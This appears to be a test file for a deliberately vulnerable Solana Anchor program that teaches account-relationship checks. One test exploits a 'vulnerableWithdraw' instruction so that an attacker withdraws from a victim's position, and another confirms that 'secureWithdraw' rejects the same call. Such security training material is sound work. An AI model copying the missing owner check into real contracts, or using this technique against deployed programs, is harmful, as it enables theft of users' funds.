import * as anchor from "@coral-xyz/anchor";
import { expect } from "chai";

describe("02 - account_relationship", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);

  const program = anchor.workspace.AccountRelationship as anchor.Program;

  it("exploit: withdraw using victim position in vulnerable instruction", async () => {
    const payer = provider.wallet as anchor.Wallet;

    const pool = anchor.web3.Keypair.generate();
    await program.methods.initPool()
      .accounts({
        pool: pool.publicKey,
        payer: payer.publicKey,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([pool])
      .rpc();

    const victim = anchor.web3.Keypair.generate();
    const attacker = anchor.web3.Keypair.generate();
    for (const k of [victim, attacker]) {
      const sig = await provider.connection.requestAirdrop(k.publicKey, 2 * anchor.web3.LAMPORTS_PER_SOL);
      await provider.connection.confirmTransaction(sig);
    }

    const victimPos = anchor.web3.Keypair.generate();
    await program.methods.initPosition()
      .accounts({
        pool: pool.publicKey,
        position: victimPos.publicKey,
        user: victim.publicKey,
        payer: payer.publicKey,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([victimPos])
      .rpc();

    // Victim deposits 100
    await program.methods.deposit(new anchor.BN(100))
      .accounts({
        pool: pool.publicKey,
        position: victimPos.publicKey,
        user: victim.publicKey,
      })
      .signers([victim])
      .rpc();

    // Attacker withdraws from victim position using vulnerable withdraw
    await program.methods.vulnerableWithdraw(new anchor.BN(60))
      .accounts({
        pool: pool.publicKey,
        position: victimPos.publicKey, // victim position supplied!
        user: attacker.publicKey,      // attacker signs
      })
      .signers([attacker])
      .rpc();

    const pos = await program.account.position.fetch(victimPos.publicKey);
    expect(pos.balance.toNumber()).to.equal(40);
  });

  it("secure: rejects withdraw when position owner mismatches signer", async () => {
    const payer = provider.wallet as anchor.Wallet;

    const pool = anchor.web3.Keypair.generate();
    await program.methods.initPool()
      .accounts({
        pool: pool.publicKey,
        payer: payer.publicKey,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([pool])
      .rpc();

    const victim = anchor.web3.Keypair.generate();
    const attacker = anchor.web3.Keypair.generate();
    for (const k of [victim, attacker]) {
      const sig = await provider.connection.requestAirdrop(k.publicKey, 2 * anchor.web3.LAMPORTS_PER_SOL);
      await provider.connection.confirmTransaction(sig);
    }

    const victimPos = anchor.web3.Keypair.generate();
    await program.methods.initPosition()
      .accounts({
        pool: pool.publicKey,
        position: victimPos.publicKey,
        user: victim.publicKey,
        payer: payer.publicKey,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([victimPos])
      .rpc();

    await program.methods.deposit(new anchor.BN(100))
      .accounts({
        pool: pool.publicKey,
        position: victimPos.publicKey,
        user: victim.publicKey,
      })
      .signers([victim])
      .rpc();

    try {
      await program.methods.secureWithdraw(new anchor.BN(60))
        .accounts({
          pool: pool.publicKey,
          position: victimPos.publicKey,
          user: attacker.publicKey,
        })
        .signers([attacker])
        .rpc();
      expect.fail("expected secureWithdraw to throw");
    } catch (e: any) {
      expect(String(e)).to.include("InvalidPositionOwner");
    }
  });
});
